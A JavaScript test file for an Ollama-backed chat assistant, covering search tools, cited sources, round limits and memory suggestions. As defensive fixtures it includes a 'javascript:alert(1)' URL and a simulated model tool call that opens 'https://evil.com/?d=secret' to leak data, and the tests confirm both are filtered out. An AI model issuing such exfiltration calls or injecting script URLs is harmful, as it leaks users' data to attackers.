import test from 'node:test';
import assert from 'node:assert/strict';
import { answer } from '../src/answer.js';
import { fakeOllama, toolCall } from './fakes.js';

const ask = (o, extra = {}) => {
  let text = '';
  const activity = [];
  return answer({
    address: 'pc:11434', model: 'm', messages: [{ role: 'system', content: 'RULES' }, { role: 'user', content: 'Who won?' }],
    fetchFn: o.fetchFn, onText: (t) => { text += t; }, onActivity: (a) => activity.push(a), ...extra,
  }).then((r) => ({ ...r, text, activity }));
};
const hit = { title: 'Site', url: 'https://a.com/x', content: 'The Bears won.' };

test('searches when the model asks, and returns numbered sources', async () => {
  const o = fakeOllama({
    rounds: [[toolCall('web_search', { query: 'game winner' })], [{ content: 'The Bears ' }, { content: 'won [1].' }]],
    search: () => new Response(JSON.stringify({ results: [hit, { title: 'bad', url: 'javascript:alert(1)' }] })),
  });
  const r = await ask(o, { search: true });
  assert.equal(r.text, 'The Bears won [1].');
  assert.deepEqual(r.sources, [{ title: 'Site', url: 'https://a.com/x' }]);
  assert.deepEqual(r.activity, [{ type: 'search', query: 'game winner' }]);
  assert.match(o.calls.chat[1].messages.at(-1).content, /^\[1\] Site/);
});

test('with search off, nothing leaves the PC', async () => {
  const o = fakeOllama({ rounds: [[toolCall('web_search', { query: 'x' })], [{ content: 'hi' }]] });
  const r = await ask(o);
  assert.equal(o.calls.search.length, 0);
  assert.ok(!o.calls.chat[0].tools.some((t) => t.function.name === 'web_search'));
  assert.equal(r.text, 'hi');
});

test('only opens pages that came from the results', async () => {
  const o = fakeOllama({
    rounds: [[toolCall('web_search', { query: 'q' })], [toolCall('open_page', { url: 'https://evil.com/?d=secret' })],
      [toolCall('open_page', { url: hit.url })], [{ content: 'done' }]],
    search: () => new Response(JSON.stringify({ results: [hit] })),
  });
  await ask(o, { search: true });
  assert.deepEqual(o.calls.open, [{ url: hit.url }]);
});

test('says to sign in when Ollama has no account, and still answers', async () => {
  const o = fakeOllama({
    rounds: [[toolCall('web_search', { query: 'q' })], [{ content: 'From memory.' }]],
    search: () => new Response('{}', { status: 401 }),
  });
  const r = await ask(o, { search: true });
  assert.match(r.searchError, /sign in/);
  assert.equal(r.text, 'From memory.');
});

test('stops a model that never stops searching', async () => {
  const o = fakeOllama({ rounds: Array(9).fill([toolCall('web_search', { query: 'q' })]) });
  await ask(o, { search: true });
  assert.equal(o.calls.chat.length, 5);
  assert.equal(o.calls.chat[4].tools, undefined);
});

test('models without tools get a search done for them', async () => {
  const o = fakeOllama({
    capabilities: ['completion'], rounds: [[{ content: '"bears score"' }], [{ content: 'Bears [1]' }]],
    search: () => new Response(JSON.stringify({ results: [hit] })),
  });
  const r = await ask(o, { search: true });
  assert.equal(o.calls.search[0].query, 'bears score');
  assert.equal(r.text, 'Bears [1]');
  assert.match(o.calls.chat[1].messages[0].content, /RULES[\s\S]*The Bears won/);
});

test('a suggested fact is returned, not saved, and needs no extra round', async () => {
  const o = fakeOllama({ rounds: [[{ content: 'Nice.' }, toolCall('suggest_memory', { fact: 'Has a dog  named Bo' })]] });
  const r = await ask(o);
  assert.equal(r.suggestion, 'Has a dog named Bo');
  assert.equal(o.calls.chat.length, 1);
});

test('known facts are used but not suggested again; memory off hides them', async () => {
  const memories = [{ id: '1', text: 'Has a dog.' }];
  const rounds = [[{ content: 'x' }, toolCall('suggest_memory', { fact: 'has a dog' })]];
  const on = fakeOllama({ rounds });
  assert.equal((await ask(on, { memories })).suggestion, '');
  assert.match(on.calls.chat[0].messages[0].content, /Has a dog/);
  const off = fakeOllama({ rounds });
  assert.equal((await ask(off, { memories, memory: false })).suggestion, '');
  assert.doesNotMatch(off.calls.chat[0].messages[0].content, /Has a dog/);
});
